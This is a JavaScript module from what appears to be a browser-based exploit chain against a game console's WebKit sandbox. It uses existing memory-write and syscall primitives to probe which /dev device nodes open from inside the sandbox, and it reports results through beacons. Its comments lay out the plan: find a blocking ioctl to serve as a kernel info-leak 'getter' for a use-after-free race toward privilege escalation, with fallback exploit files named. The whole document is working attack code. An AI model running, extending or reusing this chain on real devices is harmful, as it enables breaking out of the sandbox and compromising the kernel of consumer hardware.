// Finding 6 — getter path (A1): which /dev nodes can the WebKit sandbox open()?
//
// Reconciled G1/G2 getter hunt (14.22/finding6-getter-G1.md/G2.md): no unprivileged
// sockopt gives a persistent 4096-zone offset-0 readback. The self-contained getter
// (G1) is the generic sys_ioctl IOC_OUT copyout (0x806f6125), which fires for ANY
// sandbox-open _IOWR command with IOCPARM_LEN in [0x81,0xffe] that BLOCKS (holds the
// reclaimed EOP across the race) and RETURNS 0. Open question is purely which device
// has such a command — and the prerequisite is knowing which devices open at all.
// We only know /dev/dce + /dev/zlib today.
//
// This probe is NON-DESTRUCTIVE: open(O_RDWR|O_NONBLOCK) each candidate, record the
// fd-or-errno, nothing else. O_NONBLOCK avoids an open-time block hanging the chain.
// It cannot panic. Opened fds are intentionally leaked (process-lifetime; cheaper on
// ROP budget than forwarding each fd into a close). A2 (static) then decompiles the
// d_ioctl of each newly-openable device for a block-and-return-0 4096-zone command.
//
// Swap over payload.js. Fallbacks: dce_leak.js, dce_race.js (v2), dce_reuse.js.

const SYS_OPEN = 0x5;
// O_RDWR (=2) and O_NONBLOCK (=0x4) are defined in core.js — do not redeclare.

// Curated candidate set (~34): known-open controls (dce/zlib), positive controls
// (null/zero), and the media/GPU/audio/HMD/input nodes most plausibly on the browser
// sandbox allowlist and most likely to carry a rich blocking _IOWR handler.
const DEVS = [
  '/dev/null', '/dev/zero',                 // positive controls (must open)
  '/dev/dce', '/dev/zlib', '/dev/sce_zlib', // known-open controls + zlib name check
  '/dev/av_control', '/dev/notification0', '/dev/notification1',
  '/dev/gc', '/dev/gbase',
  '/dev/hid', '/dev/bt', '/dev/wlanbt', '/dev/bluetooth_hid',
  '/dev/ajm', '/dev/ajmi',
  '/dev/camera',
  '/dev/hmd_cmd', '/dev/hmd_3da', '/dev/hmd_mmap', '/dev/hmd_snsr', '/dev/hmd_dist',
  '/dev/hmd2_cmd',
  '/dev/s3da', '/dev/scanin', '/dev/uvd_bgt',
  '/dev/sdma', '/dev/bdemuctl',
  '/dev/a53', '/dev/mixer', '/dev/spk',
  '/dev/shm', '/dev/urandom', '/dev/cloudsd',
];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let sweep = null;

function poc_run() {
  const flags = O_RDWR | O_NONBLOCK;
  const calls = [];
  for (const nm of DEVS) {
    const path = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
    write8(path + nm.length, 0);
    calls.push(poc_syscall(SYS_OPEN, [path, flags, 0]));
  }
  // getpid is auto-prepended at slot 0, so DEVS[j] result is at slot j+1.
  sweep = { count: DEVS.length, first_slot: 1 };
  return calls;
}

function poc_main() {
  if (!sweep) {
    beacon('DEVSWEEP', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const opened = [];
  for (let j = 0; j < sweep.count; j++) {
    const ret = slot(sweep.first_slot + j);
    if (ret >= 0) opened.push(`${DEVS[j]}=${ret}`);
    beacon('DEV', `${DEVS[j]} ret=${ret}`);
    if ((j & 7) === 7) flush_beacons();
  }
  flush_beacons();
  beacon('DEVSWEEP', `opened=${opened.length}/${sweep.count} [${opened.join(' ')}]`);
  flush_beacons();
}
